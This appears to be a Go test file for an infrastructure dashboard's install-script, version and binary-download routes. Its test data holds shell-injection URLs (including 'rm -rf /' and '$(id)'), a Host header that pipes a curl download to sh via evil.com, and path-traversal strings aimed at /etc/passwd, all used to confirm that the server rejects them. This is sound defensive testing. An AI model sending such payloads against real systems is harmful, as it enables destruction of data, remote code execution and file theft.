package telemetry

import (
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/go-chi/chi/v5"

	"github.com/infradash/infradash/deploy"
	"github.com/infradash/infradash/internal/server/config"
	"github.com/infradash/infradash/internal/server/core"
	"github.com/infradash/infradash/internal/server/settings"
	"github.com/infradash/infradash/pkg/protocol"
)

// rootModule builds a module able to serve the root routes that need no
// database.
func rootModule(t *testing.T, cfg *config.Config) (*Module, http.Handler) {
	t.Helper()
	m := newModule(&core.Deps{Config: cfg, Settings: new(settings.Store)}, nil)
	r := chi.NewRouter()
	m.RegisterRootRoutes(r)
	return m, r
}

func get(h http.Handler, path, host string, header map[string]string) *httptest.ResponseRecorder {
	req := httptest.NewRequest(http.MethodGet, path, nil)
	if host != "" {
		req.Host = host
	}
	for k, v := range header {
		req.Header.Set(k, v)
	}
	rec := httptest.NewRecorder()
	h.ServeHTTP(rec, req)
	return rec
}

func errorCode(t *testing.T, rec *httptest.ResponseRecorder) string {
	t.Helper()
	var body struct {
		Error struct{ Code string } `json:"error"`
	}
	if err := json.Unmarshal(rec.Body.Bytes(), &body); err != nil {
		t.Fatalf("not a JSON error body: %q", rec.Body.String())
	}
	return body.Error.Code
}

func TestEmbeddedInstallScriptHasPlaceholder(t *testing.T) {
	if !strings.Contains(string(deploy.InstallScript), serverURLPlaceholder) {
		t.Fatal("deploy/install.sh does not contain the server URL placeholder")
	}
}

func TestRenderInstallScript(t *testing.T) {
	tpl := []byte("DEFAULT_SERVER='" + serverURLPlaceholder + "'\necho " + serverURLPlaceholder + "\n")
	out, err := renderInstallScript(tpl, "https://dash.example.com:8443/infra")
	if err != nil {
		t.Fatal(err)
	}
	if string(out) != "DEFAULT_SERVER='https://dash.example.com:8443/infra'\necho https://dash.example.com:8443/infra\n" {
		t.Fatalf("rendered %q", out)
	}
	for _, bad := range []string{"", "https://x/'; rm -rf / #", "https://x/$(id)", "https://a b", "ftp://x",
		"https://x/`id`", "https://x/\"", "https://x\n", "https://user@x"} {
		if _, err := renderInstallScript(tpl, bad); err == nil {
			t.Errorf("unsafe URL %q accepted", bad)
		}
	}
}

func TestInstallScriptRoute(t *testing.T) {
	_, h := rootModule(t, &config.Config{PublicURL: "https://dash.example.com"})
	rec := get(h, "/install.sh", "", nil)
	if rec.Code != http.StatusOK {
		t.Fatalf("status %d: %s", rec.Code, rec.Body)
	}
	if ct := rec.Header().Get("Content-Type"); !strings.HasPrefix(ct, "text/x-shellscript") {
		t.Fatalf("content type %q", ct)
	}
	if rec.Header().Get("Cache-Control") != "no-store" {
		t.Fatalf("cache control %q", rec.Header().Get("Cache-Control"))
	}
	body := rec.Body.String()
	if !strings.Contains(body, "DEFAULT_SERVER='https://dash.example.com'") || strings.Contains(body, serverURLPlaceholder) {
		t.Fatal("server URL not baked in")
	}
	if !strings.HasPrefix(body, "#!") {
		t.Fatal("not a script")
	}

	// Without configuration the request host is used...
	_, h = rootModule(t, &config.Config{})
	rec = get(h, "/install.sh", "dash.lan:8080", nil)
	if rec.Code != http.StatusOK || !strings.Contains(rec.Body.String(), "DEFAULT_SERVER='http://dash.lan:8080'") {
		t.Fatalf("host fallback: %d", rec.Code)
	}
	// ...unless it could break out of the shell quotes.
	rec = get(h, "/install.sh", "evil.com';curl${IFS}x|sh;'", nil)
	if rec.Code != http.StatusInternalServerError || errorCode(t, rec) != "internal" {
		t.Fatalf("unsafe host served: %d %s", rec.Code, rec.Body)
	}
	if strings.Contains(rec.Body.String(), "evil") {
		t.Fatal("unsafe host echoed back")
	}
}

func TestVersionRoute(t *testing.T) {
	m, h := rootModule(t, &config.Config{Version: "1.2.3"})
	fixed := time.Date(2026, 12, 15, 10, 0, 0, 0, time.UTC)
	m.now = func() time.Time { return fixed }
	rec := get(h, protocol.PathVersion, "", nil)
	if rec.Code != http.StatusOK {
		t.Fatalf("status %d", rec.Code)
	}
	if d, err := http.ParseTime(rec.Header().Get("Date")); err != nil || !d.Equal(fixed) {
		t.Fatalf("Date header %q", rec.Header().Get("Date"))
	}
	var v map[string]any
	if err := json.Unmarshal(rec.Body.Bytes(), &v); err != nil {
		t.Fatal(err)
	}
	if len(v) != 2 || v["version"] != "1.2.3" || v["protocol_version"] != float64(protocol.Version) {
		t.Fatalf("body %v", v)
	}
}

func TestArtifactFor(t *testing.T) {
	if name, ok := artifactFor("linux", "arm64", "infradash-installer"); !ok || name != "linux-arm64-infradash-installer" {
		t.Fatalf("got %q %v", name, ok)
	}
	for _, c := range [][3]string{
		{"windows", "amd64", "infradash-agent"}, {"linux", "386", "infradash-agent"}, {"linux", "amd64", "bash"},
		{"linux", "amd64", "../infradash-agent"}, {"..", "amd64", "infradash-agent"}, {"linux", "amd64", ""},
		{"Linux", "amd64", "infradash-agent"}, {"linux", "amd64", "infradash-agent/../../etc/passwd"},
	} {
		if _, ok := artifactFor(c[0], c[1], c[2]); ok {
			t.Errorf("accepted %v", c)
		}
	}
}

func TestParseChecksums(t *testing.T) {
	a := strings.Repeat("a", 64)
	b := strings.Repeat("B", 64)
	got := parseChecksums([]byte(a + "  linux-amd64-infradash-agent\n" + b + " *linux-arm64-infradash-agent\n" +
		"garbage line here\nzz  name\n\n" + strings.Repeat("c", 63) + "  short\n"))
	if len(got) != 2 || got["linux-amd64-infradash-agent"] != a || got["linux-arm64-infradash-agent"] != strings.ToLower(b) {
		t.Fatalf("parsed %v", got)
	}
}

// distDir creates a dist directory with an amd64 agent and its checksum.
func distDir(t *testing.T) string {
	t.Helper()
	dir := t.TempDir()
	write := func(name, content string) {
		if err := os.WriteFile(filepath.Join(dir, name), []byte(content), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	write("linux-amd64-infradash-agent", "ELF-agent-binary")
	write("secret.txt", "do not serve")
	sum := strings.Repeat("ab", 32)
	write(checksumsFile, sum+"  linux-amd64-infradash-agent\n"+sum+"  linux-arm64-infradash-agent\n")
	// An allow-listed name that is a directory must not be served.
	if err := os.Mkdir(filepath.Join(dir, "linux-arm64-infradash-installer"), 0o755); err != nil {
		t.Fatal(err)
	}
	return dir
}

func TestDownloadRoutes(t *testing.T) {
	dir := distDir(t)
	m, h := rootModule(t, &config.Config{DistDir: dir})

	rec := get(h, protocol.PathDownload+"/linux/amd64/infradash-agent", "", nil)
	if rec.Code != http.StatusOK || rec.Body.String() != "ELF-agent-binary" {
		t.Fatalf("download: %d %q", rec.Code, rec.Body)
	}
	if rec.Header().Get("Content-Type") != "application/octet-stream" ||
		rec.Header().Get("Content-Disposition") != `attachment; filename="infradash-agent"` {
		t.Fatalf("headers %v", rec.Header())
	}
	rec = get(h, protocol.PathDownload+"/linux/amd64/infradash-agent", "", map[string]string{"Range": "bytes=0-2"})
	if rec.Code != http.StatusPartialContent || rec.Body.String() != "ELF" {
		t.Fatalf("range: %d %q", rec.Code, rec.Body)
	}

	for _, path := range []string{
		"/linux/arm64/infradash-agent",               // allowed but not deployed
		"/linux/arm64/infradash-installer",           // a directory
		"/windows/amd64/infradash-agent",             // os not allowed
		"/linux/amd64/secret.txt",                    // binary not allowed
		"/linux/amd64/..%2f..%2fetc%2fpasswd",        // encoded traversal
		"/linux/..%2f..%2f/infradash-agent",          // traversal in arch
		"/linux/amd64/infradash-agent%00.txt",        // NUL byte
		"/linux/amd64/infradash-agent/../secret.txt", // dot segments
	} {
		rec := get(h, protocol.PathDownload+path, "", nil)
		if rec.Code != http.StatusNotFound {
			t.Errorf("%s: status %d", path, rec.Code)
			continue
		}
		if rec.Body.Len() > 0 && strings.HasPrefix(rec.Header().Get("Content-Type"), "application/json") &&
			errorCode(t, rec) != "not_found" {
			t.Errorf("%s: body %s", path, rec.Body)
		}
	}

	rec = get(h, protocol.PathChecksums, "", nil)
	if rec.Code != http.StatusOK || !strings.HasPrefix(rec.Header().Get("Content-Type"), "text/plain") ||
		!strings.Contains(rec.Body.String(), "linux-amd64-infradash-agent") {
		t.Fatalf("checksums: %d %v", rec.Code, rec.Header())
	}

	bins := m.distBinaries()
	if len(bins) != 1 || bins[0].Arch != "amd64" || bins[0].Binary != "infradash-agent" || bins[0].OS != "linux" ||
		bins[0].Size != int64(len("ELF-agent-binary")) || bins[0].SHA256 != strings.Repeat("ab", 32) {
		t.Fatalf("binaries %+v", bins)
	}

	// Missing dist directory content: JSON 404s and an empty binaries list.
	m, h = rootModule(t, &config.Config{DistDir: t.TempDir()})
	if rec := get(h, protocol.PathChecksums, "", nil); rec.Code != http.StatusNotFound || errorCode(t, rec) != "not_found" {
		t.Fatalf("missing checksums: %d", rec.Code)
	}
	if rec := get(h, protocol.PathDownload+"/linux/amd64/infradash-agent", "", nil); rec.Code != http.StatusNotFound ||
		errorCode(t, rec) != "not_found" {
		t.Fatalf("missing binary: %d", rec.Code)
	}
	if bins := m.distBinaries(); bins == nil || len(bins) != 0 {
		t.Fatalf("binaries without dist: %#v", bins)
	}
}
